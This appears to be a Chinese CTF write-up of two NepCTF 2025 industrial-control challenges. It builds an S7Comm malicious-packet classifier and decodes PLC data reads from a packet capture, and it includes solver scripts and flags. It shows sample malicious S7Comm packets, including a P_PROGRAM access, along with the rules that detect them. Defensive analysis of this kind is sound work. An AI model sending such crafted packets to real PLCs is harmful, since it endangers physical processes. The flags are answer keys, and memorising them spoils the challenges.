> 薯饼最近给开了15年的工厂产线接上了互联网，但似乎抠门的薯饼没有采购新的设备，因此他只能自己实现一个SIEM。但是这个SIEM的准确度似乎欠佳。我们准备了一些流，你能帮助薯饼判断这些流是否是恶意的吗？
>
> **对于每一个报文，其给出格式如下**
>
> text
>
> ```
> 1    <depth><overflow><waterActuator><packet>     1BYTE    1BYTE       1BYTE      nBYTEs    0x001f50 0x001f60    0x001f70
> ```
>
> 其中depth为水罐的水深度传感器数值，overflow为逻辑输出“是否溢出”，waterActuator为水闸开关，packet为操作报文。
>
> **当认为某报文为恶意时，请输入1，否则请输入0**
>
> **薯饼准备了功能2，让你能够快速了解报文内容，请每次给他一个纯报文字符串（注意不含depth等前三字节），如下是一个输入例子。**
>
> text
>
> ```
> 1b'\x03\x00\x00\x19\x02\xf0\x802\x01\x00\x00\x08\xfc\x00\x08\x00\x00\x1e\x01\x00\x00\x00\x00\x00\x01'
> ```
>
> 特别地，薯饼的控制单元架号为2300，存储的DB号为1002。

### Solution

也是给我抢到🩸了😋

![NepCTF2025-14](./images/14.webp)

水罐有水位 (depth)、溢出 (overflow)、水闸 (waterActuator) 三个状态

从题目暗示的DB号、架号和报文格式可以推断协议是 S7Comm

经过分析，一个报文被判定为恶意的依据与水罐的物理状态无关，恶意行为完全体现在其S7Comm协议的构造层面

以下是识别恶意报文的特征，一个报文只要满足其中任意一条就视为恶意

**恶意特征 1：非法功能调用**

- **规则**: 报文的COTP（面向连接的传输协议）参数字节**不等于 `0x80`**。这个关键字节是服务器发来的完整数据流中的**第10个字节**（索引为9）。
- **解释**: 在标准的S7通信数据传输中，这个字节通常是 `0x80`。在此题目中，出题人将 `0x81` 到 `0x89` 的值用作代表各种被禁止的特殊功能（如系统诊断、代码上传等）的标志。这是最高优先级的恶意特征。
- **恶意报文示例**:

text

```
1# 第10个字节是 0x85 (正常应为 0x80)
2                                            ↓↓
355 00 01 03 00 00 21 02 f0 85 32 01 00 00 08 fc 00 10 00 00 29 00 00 00 00 00 09 50 5f 50 52 4f 47 52 41 4d
```

**恶意特征 2：访问未授权内存区域**

- **规则**: 报文是一个标准数据包（COTP参数为 `0x80`），但其数据载荷中包含了ASCII字符串 **`P_PROGRAM`**。
- **解释**: `P_PROGRAM` 是西门子PLC中一个受保护的系统程序内存区。任何尝试直接读写该区域的通信都属于高危的未授权操作，意图篡改PLC的核心逻辑。
- **恶意报文示例**:

text

```
1# 报文尾部包含了 P_PROGRAM 的ASCII码（505f50524f4752414d）
2                                                                                                                                     ↓                                       ↓
382 00 01 03 00 00 21 02 f0 80 32 01 00 00 08 fc 00 10 00 00 29 00 00 00 00 00 09 50 5f 50 52 4f 47 52 41 4d
```

**恶意特征 3：特定长度的畸形短报文**

- **规则**: 报文是一个标准数据包（COTP参数为 `0x80`），且不含`P_PROGRAM`，但其TPKT头中声明的总长度**恰好为25字节** (`\x00\x19`)。
- **解释**: 这是最隐蔽的规则。在此题的流量中，存在两种看似一样的短 `0x80` 包。长度为19字节的包是正常的ACK（确认）包，而长度恰好为25字节的包是一种恶意构造的、不完整的或用于探测的畸形报文。
- **恶意报文示例**:

text

```
1# TPKT长度字段 (数据流第6、7字节) 的值是 0x0019 (25)
2                         ↓     ↓
395 00 01 03 00 00 19 02 f0 80 32 01 00 00 08 fc 00 08 00 00 1e 01 00 00 00 00 00 01
```

任何不满足以上三条规则中任意一条的报文，都可以被视为正常。

python

```python
1#!/usr/bin/env python3
2from pwn import *
3
4# --- 配置 ---
5HOST = "nepctf30-5qbd-u00j-45hi-9vvqo4prp833.nepctf.com"
6PORT = 443
7# context.log_level = 'debug'
8
9# --- 规则参数 ---
10DB_NUMBER_BYTES = b'\x03\xea' # DB 1002
11LONG_PACKET_THRESHOLD = 30 # 用于区分真实数据请求和简短ACK的长度阈值
12MALFORMED_SHORT_PACKET_LENGTH = 25 # 我们发现的恶意短包的特定长度
13
14# --- 连接服务器 ---
15p = remote(HOST, PORT, ssl=True)
16
17# --- 选择功能1 ---
18p.sendlineafter(b'> ', b'1')
19log.info("已选择功能1")
20p.recvuntil(b'the correct data unit reference should be 2300.\n    \n')
21
22try:
23    for i in range(100):
24        # 接收并打印服务器提示
25        prompt_line = p.recvline().decode().strip()
26        log.info(f"收到提示: {prompt_line}")
27
28        # 接收并解析报文
29        data_line = p.recvline().strip()
30        try:
31            raw_bytes = eval(data_line)
32        except Exception as e:
33            log.error(f"无法解析报文: {data_line}, 错误: {e}")
34            break
35
36        # 提取关键信息
37        depth = raw_bytes[0]
38        cotp_param = raw_bytes[9]
39        s7_packet = raw_bytes[3:]
40        tpkt_length = u16(s7_packet[2:4], endian='big')
41
42        # --- 判断逻辑 ---
43        is_malicious = False
44        reason = "判定为正常 (未命中任何恶意规则)"
45
46        # 规则A: 非法功能调用
47        if cotp_param != 0x80:
48            is_malicious = True
49            reason = f"恶意 (规则A): COTP参数为 {hex(cotp_param)} (非0x80)。"
50
51        # 规则B: 访问非法区域
52        elif b'P_PROGRAM' in raw_bytes:
53            is_malicious = True
54            reason = f"恶意 (规则B): 报文中包含 'P_PROGRAM' 关键字。"
55
56        # 规则C: 畸形的短包
57        elif tpkt_length == MALFORMED_SHORT_PACKET_LENGTH:
58             is_malicious = True
59             reason = f"恶意 (规则C): 发现TPKT长度为 {tpkt_length} 的畸形短包。"
60
61        # --- 打印分析过程和结果 ---
62        print("-" * 60)
63        log.info(f"正在分析 Packet {i} (depth={depth})")
64        print(f"  - 原始数据 (hex): {raw_bytes.hex()}")
65        print(f"  - TPKT 长度: {tpkt_length}, COTP 参数: {hex(cotp_param)}")
66
67        # --- 发送判断并打印 ---
68        decision = '1' if is_malicious else '0'
69        if is_malicious:
70            log.warning(reason)
71        else:
72            log.success(reason)
73
74        p.sendlineafter(b'/ SIEM > ', decision.encode())
75        print(f"  - 已发送判断: '{decision}'")
76        print("-" * 60)
77
78    log.success("所有100个报文处理完毕")
79    p.interactive()
80
81except Exception as e:
82    log.error(f"脚本出现异常: {e}")
83finally:
84    p.close()
```

![NepCTF2025-15](./images/15.webp)

flag

```
🚩NepCTF{5f0aad89-eb5b-57f7-6d1e-7712871cad43}
```

## 薯饼的PLC

### Challenge

> 薯饼在二手市场淘了一个十五年前的全新成色PLC，他效仿GeekLogic在存储区里放了点东西。为了将这份喜悦分享出去，他将PLC映射到了互联网上。我们捕捉到了一段他通信时的流量，你能猜出他存了什么嘛？

### Solution

唉，赛后做出来了，可惜晚了🥲😭😭😭先贴张提交正确的图

![NepCTF2025-16](./images/16.webp)

因为先在群里和薯饼师傅确认过了协议是s7comm所以才决定重做这道题

wireshark没有分析出s7comm，接下来用tshark强制解析

cmd

```cmd
1tshark -r a.pcap -d tcp.port==11102,tpkt -O s7comm > a.txt
```

下面是提取出来的 a.txt 的部分内容

text

```
1Frame 12: 103 bytes on wire (824 bits), 103 bytes captured (824 bits)
2Linux cooked capture v2
3Internet Protocol Version 4, Src: 127.0.0.1, Dst: 127.0.0.1
4Transmission Control Protocol, Src Port: 58370, Dst Port: 11102, Seq: 1, Ack: 1, Len: 31
5TPKT, Version: 3, Length: 31
6ISO 8073/X.224 COTP Connection-Oriented Transport Protocol
7S7 Communication
8    Header: (Job)
9        Protocol Id: 0x32
10        ROSCTR: Job (1)
11        Redundancy Identification (Reserved): 0x0000
12        Protocol Data Unit Reference: 2300
13        Parameter length: 14
14        Data length: 0
15    Parameter: (Read Var)
16        Function: Read Var (0x04)
17        Item count: 1
18        Item [1]: (DB 1002.DBX 1002.0 BYTE 1)
19            Variable specification: 0x12
20            Length of following address specification: 10
21            Syntax Id: S7ANY (0x10)
22            Transport size: BYTE (2)
23            Length: 1
24            DB number: 1002
25            Area: Data blocks (DB) (0x84)
26            Address: 0x001f50
27                .... .000 0001 1111 0101 0... = Byte Address: 1002
28                .... .... .... .... .... .000 = Bit Address: 0
```

发现客户端执行的唯一操作是 **Read Var (读取变量)**，每次请求都只读取一个字节（BYTE 1），结合题目要求很容易想到接下来要做的就是把读取的变量按顺序排列拼接起来

再多翻几条流量发现客户端在循环读取两个主要数据块**DB 1002** 和 **DB 1003**中的变量，接下来拼接的时候得分开来

用脚本从 a.txt 中提取出所有 S7 通信的请求和响应，并将其保存到 plc_data.csv 文件中方便后续进一步的分析

python

```python
1import re
2import csv
3import os
4
5def extract_s7_data(input_file, output_file):
6    """
7    Parses a Wireshark-like text dump to extract S7 "Read Var" requests
8    and their corresponding "Ack_Data" responses, then saves them to a CSV file.
9
10    Args:
11        input_file (str): The path to the input text file (e.g., 'b.txt').
12        output_file (str): The path to the output CSV file.
13    """
14    if not os.path.exists(input_file):
15        print(f"Error: Input file '{input_file}' not found.")
16        return
17
18    try:
19        with open(input_file, 'r', encoding='utf-8') as f:
20            content = f.read()
21    except Exception as e:
22        print(f"Error reading file: {e}")
23        return
24
25    # Split the entire text file into individual frame chunks.
26    # The initial split creates an empty string at the beginning, so we slice it off.
27    frames_text = re.split(r'\nFrame ', content)
28    if frames_text:
29        frames_text[0] = frames_text[0].replace('--- START OF FILE b.txt ---\n\nFrame ', '', 1)
30
31    extracted_data = []
32
33    # Regex patterns to find request and response frames and their data
34    request_pattern = re.compile(
35        r'^(?P<req_frame>\d+):.*?'
36        r'ROSCTR: Job \(1\).*?'
37        r'Function: Read Var.*?'
38        r'Item \[1\]: \((?P<address>DB \d+\.DBX \d+\.\d+ BYTE 1)\)',
39        re.DOTALL | re.MULTILINE
40    )
41
42    response_pattern = re.compile(
43        r'^(?P<res_frame>\d+):.*?'
44        r'ROSCTR: Ack_Data \(3\).*?'
45        r'Data: (?P<value>\w+)',
46        re.DOTALL | re.MULTILINE
47    )
48
49    i = 0
50    while i < len(frames_text):
51        # Look for a request frame
52        match_request = request_pattern.search(frames_text[i])
53
54        if match_request:
55            req_frame_num = match_request.group('req_frame')
56            address = match_request.group('address')
57
58            # Search for the *next* response frame
59            j = i + 1
60            while j < len(frames_text):
61                match_response = response_pattern.search(frames_text[j])
62                if match_response:
63                    res_frame_num = match_response.group('res_frame')
64                    # The value is returned in hexadecimal, convert to decimal integer
65                    value = int(match_response.group('value'), 16)
66
67                    # Store the complete transaction
68                    extracted_data.append([req_frame_num, address, res_frame_num, value])
69                    break  # Found the response, stop searching
70                j += 1
71        i += 1
72
73    # Write the extracted data to the CSV file
74    try:
75        with open(output_file, 'w', newline='', encoding='utf-8') as csvfile:
76            writer = csv.writer(csvfile)
77            writer.writerow(['Request Frame', 'Address Read', 'Response Frame', 'Value (Decimal)'])
78            writer.writerows(extracted_data)
79        print(f"✅ Successfully extracted {len(extracted_data)} data points to '{output_file}'")
80    except Exception as e:
81        print(f"Error writing to CSV file: {e}")
82
83# --- Main execution ---
84if __name__ == "__main__":
85    extract_s7_data('a.txt', 'plc_data.csv')
```

提取出来的文件长这样：

csv

```csv
1Request Frame,Address Read,Response Frame,Value (Decimal)
212,DB 1002.DBX 1002.0 BYTE 1,14,48
316,DB 1002.DBX 1002.1 BYTE 1,17,49
419,DB 1002.DBX 1002.2 BYTE 1,20,48
522,DB 1002.DBX 1002.3 BYTE 1,23,48
625,DB 1003.DBX 1016.3 BYTE 1,26,50
728,DB 1002.DBX 1002.4 BYTE 1,29,49
831,DB 1003.DBX 1016.4 BYTE 1,32,48
934,DB 1002.DBX 1002.5 BYTE 1,35,49
1037,DB 1002.DBX 1002.6 BYTE 1,38,49
1140,DB 1002.DBX 1002.7 BYTE 1,41,48
1243,DB 1003.DBX 1016.7 BYTE 1,44,48
1346,DB 1002.DBX 1003.0 BYTE 1,47,48
1449,DB 1002.DBX 1003.1 BYTE 1,50,49
1552,DB 1002.DBX 1003.2 BYTE 1,53,49
1655,DB 1002.DBX 1003.3 BYTE 1,56,48
17...	...	...	...
```

可以发现和前面观察到的结果是一致的，用脚本将数据按DB块分开，然后按地址排序，最后将数值转换成字符并拼接起来即可

python

```python
1import csv
2import re
3
4def solve_plc_puzzle(csv_file_path):
5    """
6    Reads the extracted PLC data from a CSV, sorts it by memory address,
7    and decodes the hidden ASCII messages.
8
9    Args:
10        csv_file_path (str): The path to the input CSV file.
11    """
12    # Dictionaries to store data, mapping a sortable address tuple to its value
13    # Format: {(byte_address, bit_address): value}
14    db_1002_data = {}
15    db_1003_data = {}
16
17    # Regex to parse the address string like "DB 1002.DBX 1002.0 BYTE 1"
18    address_pattern = re.compile(r'DB (\d+)\.DBX (\d+)\.(\d+)')
19
20    try:
21        with open(csv_file_path, 'r', newline='', encoding='utf-8') as f:
22            reader = csv.DictReader(f)
23            for row in reader:
24                address_str = row['Address Read']
25                # The CSV has space before the value header, handle it.
26                value = int(row['Value (Decimal)'])
27
28                match = address_pattern.match(address_str)
29                if not match:
30                    continue
31
32                db_num = int(match.group(1))
33                byte_addr = int(match.group(2))
34                bit_addr = int(match.group(3))
35
36                # Use a tuple of integers for easy and correct sorting
37                sortable_address = (byte_addr, bit_addr)
38
39                if db_num == 1002:
40                    db_1002_data[sortable_address] = value
41                elif db_num == 1003:
42                    db_1003_data[sortable_address] = value
43
44    except FileNotFoundError:
45        print(f"Error: The file '{csv_file_path}' was not found.")
46        return
47    except Exception as e:
48        print(f"An error occurred: {e}")
49        return
50
51    # Sort the dictionary keys (addresses) to get the correct logical order
52    sorted_keys_1002 = sorted(db_1002_data.keys())
53    sorted_keys_1003 = sorted(db_1003_data.keys())
54
55    # Convert the sorted values to characters and join them into a string
56    # We ignore null bytes (value 0) as they are often used as terminators or padding
57    message_1002 = "".join([chr(db_1002_data[key]) for key in sorted_keys_1002 if db_1002_data[key] != 0])
58    message_1003 = "".join([chr(db_1003_data[key]) for key in sorted_keys_1003 if db_1003_data[key] != 0])
59
60    print("✅ Data processed successfully. Here is the restored content:\n")
61    print("="*40)
62    print("🔍 Content from Data Block 1002:")
63    print("="*40)
64    print(message_1002)
65    print("\n")
66    print("="*40)
67    print("🔍 Content from Data Block 1003:")
68    print("="*40)
69    print(message_1003)
70    print("\n")
71
72
73# --- Main execution ---
74if __name__ == "__main__":
75    solve_plc_puzzle('plc_data.csv')
```

运行结果如下：

text

```
1✅ Data processed successfully. Here is the restored content:
2
3========================================
4🔍 Content from Data Block 1002:
5========================================
60100111001100101011100000100001101010100010001100111101100111000001100010110010100110111001101100110011000110001001110000010110101100001001100110011011001100101001011010110011000111001001101000011010100101101001101000110010100110001001110000010110100110010001100100011011101100010001101000011100000111001001110010011001000110011011001000110010101111101
7
8
9========================================
10🔍 Content from Data Block 1003:
11========================================
12200120011210211010011101010222111102220200220020021112020012020011112121110122000202201100012111120220121122211001
```

把**DB 1002**的内容二进制转ASCII就能拿到flag了（显然**DB 1003**的内容是没用的干扰数据），直接赛博厨子一把梭[From Binary - CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Binary('None',8)&input=MDEwMDExMTAwMTEwMDEwMTAxMTEwMDAwMDEwMDAwMTEwMTAxMDEwMDAxMDAwMTEwMDExMTEwMTEwMDExMTAwMDAwMTEwMDAxMDExMDAxMDEwMDExMDExMTAwMTEwMTEwMDExMDAxMTAwMDExMDAwMTAwMTExMDAwMDAxMDExMDEwMTEwMDAwMTAwMTEwMDExMDAxMTAxMTAwMTEwMDEwMTAwMTAxMTAxMDExMDAxMTAwMDExMTAwMTAwMTEwMTAwMDAxMTAxMDEwMDEwMTEwMTAwMTEwMTAwMDExMDAxMDEwMDExMDAwMTAwMTExMDAwMDAxMDExMDEwMDExMDAxMDAwMTEwMDEwMDAxMTAxMTEwMTEwMDAxMDAwMTEwMTAwMDAxMTEwMDAwMDExMTAwMTAwMTExMDAxMDAxMTAwMTAwMDExMDAxMTAxMTAwMTAwMDExMDAxMDEwMTExMTEwMQ)

flag

```
🚩NepCTF{81e76f18-a36e-f945-4e18-227b489923de}
```
